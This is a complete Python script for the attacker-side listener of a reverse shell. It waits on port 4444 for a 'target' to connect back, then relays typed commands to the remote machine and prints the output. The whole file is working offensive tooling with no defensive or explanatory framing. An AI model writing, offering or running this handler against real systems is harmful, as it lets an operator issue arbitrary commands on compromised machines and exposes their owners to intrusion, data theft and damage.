import socket

def start_listener():
    host = "0.0.0.0" 
    port = 4444
    
    # Create a socket to listen for connections
    s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    s.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
    s.bind((host, port))
    s.listen(1)
    
    print(f"[*] Waiting for connection on port {port}...")
    print("[*] Please wait for the target to connect...")
    
    # Accept the incoming connection
    conn, addr = s.accept()
    print(f"\n[+] Connection established from {addr[0]}:{addr[1]}")
    print("[+] You can now type commands below:\n")
    
    while True:
        try:
            # Read the command
            cmd = input("Shell> ")
            if cmd.lower() in ["exit", "quit"]:
                break
                
            # Send the command to the target
            conn.send((cmd + "\n").encode())
            
            # Receive the response
            response = conn.recv(8192).decode(errors="ignore")
            print(response, end="")
            
        except KeyboardInterrupt:
            print("\n[-] Closing connection...")
            break
        except Exception as e:
            print(f"\n[-] Error: {e}")
            break
    
    conn.close()
    s.close()

if __name__ == "__main__":
    start_listener()